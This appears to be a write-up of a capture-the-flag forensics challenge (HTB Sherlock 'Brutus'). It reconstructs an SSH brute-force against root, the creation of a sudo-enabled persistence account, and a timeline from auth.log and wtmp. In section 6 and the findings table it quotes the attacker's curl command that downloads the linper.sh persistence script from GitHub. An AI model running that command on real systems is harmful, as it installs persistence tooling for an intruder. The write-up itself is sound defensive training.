# HTB Sherlock - Brutus

## Overview

Brutus is a Digital Forensics and Incident Response (DFIR) challenge focused on investigating a Linux server compromise using authentication and session logs. The investigation involves analysing `auth.log` and `wtmp` artefacts to identify how an attacker gained access, established persistence, and performed post-compromise activities.

## Skills Demonstrated

- Linux Log Analysis
- Digital Forensics Investigation
- SSH Brute-Force Detection
- Authentication Log Analysis
- Incident Response
- Timeline Reconstruction
- MITRE ATT&CK Mapping
- Persistence Analysis

---

## Scenario

A Linux server was targeted by an SSH brute-force attack. After successfully compromising the root account, the attacker established persistence by creating a new privileged user account and carried out further actions on the system. The objective was to reconstruct the attack timeline using the provided forensic artefacts.

---

## Investigation Process

### 1. Identifying the Brute-Force Attack

The first step was examining the authentication log for failed SSH login attempts.

```powershell
findstr "Failed password" auth.log
```

The output revealed numerous authentication failures originating from a single IP address and targeting multiple usernames, indicating a brute-force attack.

![Brute Force Attempts](images/bruteforce_attempts.png)

**Finding:** The attack originated from IP address **65.2.161.68**.

---

### 2. Identifying the Compromised Account

To determine whether the attack was successful, successful authentication events were reviewed.

```powershell
findstr /c:"Accepted password" auth.log
```

The log showed that the attacker successfully authenticated as the root user.

![Root Login Success](images/root_login_success.png)

**Finding:** The compromised account was **root**.

---

### 3. Analysing Interactive Login Sessions

The binary `wtmp` file was analysed using the supplied Python parser to identify interactive user sessions.

```powershell
python utmp.py wtmp
```

The output revealed the attacker's interactive SSH session and associated login timestamp.

![Attacker Session](images/attacker_session_wtmp.png)

**Finding:** The attacker established an interactive session on **2024-03-06 06:32:45 UTC**.

---

### 4. Investigating Persistence Mechanisms

To identify persistence activity, the logs were searched for references to the newly created account.

```powershell
findstr "cyberjunkie" auth.log
```

The log showed the creation of a new local user account named `cyberjunkie`.

![Account Creation](images/cyberjunkie_account_creation.png)

**Finding:** The attacker created a new local account named **cyberjunkie** to maintain access.

---

### 5. Analysing Privilege Assignment

Additional log analysis revealed modifications to the account's group membership.

```powershell
findstr "cyberjunkie" auth.log
```

The new account was added to the sudo group, granting administrative privileges.

![Sudo Privileges](images/sudo_group_assignment.png)

**Finding:** The attacker granted **sudo** privileges to the persistence account.

---

### 6. Investigating Post-Compromise Activity

The authentication log also recorded commands executed using sudo privileges.

```powershell
findstr "linper" auth.log
```

The attacker downloaded an external script directly from GitHub.

```text
/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh
```

![Linper Download](images/linper_script_download.png)

**Finding:** The attacker downloaded the `linper.sh` script using elevated privileges.

---

## Attack Timeline

| Time (UTC) | Activity |
|------------|-----------|
| 06:31:31 | SSH brute-force attack begins |
| 06:31:40 | Successful authentication as root |
| 06:32:45 | Interactive SSH session established |
| 06:34:18 | cyberjunkie account created |
| 06:35:15 | cyberjunkie added to sudo group |
| 06:37:24 | Initial root session ends |
| 06:37:35 | Login using cyberjunkie account |
| 06:39:38 | linper.sh downloaded using sudo |

---

## MITRE ATT&CK Mapping

| Technique ID | Technique |
|-------------|-----------|
| T1110 | Brute Force |
| T1136.001 | Create Account: Local Account |
| T1098 | Account Manipulation |
| T1059 | Command and Scripting Interpreter |

---

## Key Findings

| Finding | Value |
|----------|--------|
| Attacker IP Address | 65.2.161.68 |
| Compromised Account | root |
| Interactive Login Time | 2024-03-06 06:32:45 UTC |
| Session Number | 37 |
| Persistence Account | cyberjunkie |
| Persistence Technique | T1136.001 - Create Account: Local Account |
| SSH Session End Time | 2024-03-06 06:37:24 UTC |
| Script Download Command | `/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh` |

---

## Conclusion

This investigation reconstructed a successful SSH brute-force compromise using Linux authentication and session artefacts. Analysis of `auth.log` identified the attacker's source IP address and successful compromise of the root account, while `wtmp` records revealed the attacker's interactive login session. Following initial access, the attacker established persistence by creating a new user account, granted administrative privileges through group membership modifications, and downloaded additional tooling to the compromised host. This challenge demonstrated how system authentication logs can be used to reconstruct attacker activity and build an accurate incident timeline.

---

## Completion Badge

![Completion Badge](images/completion_badge.png)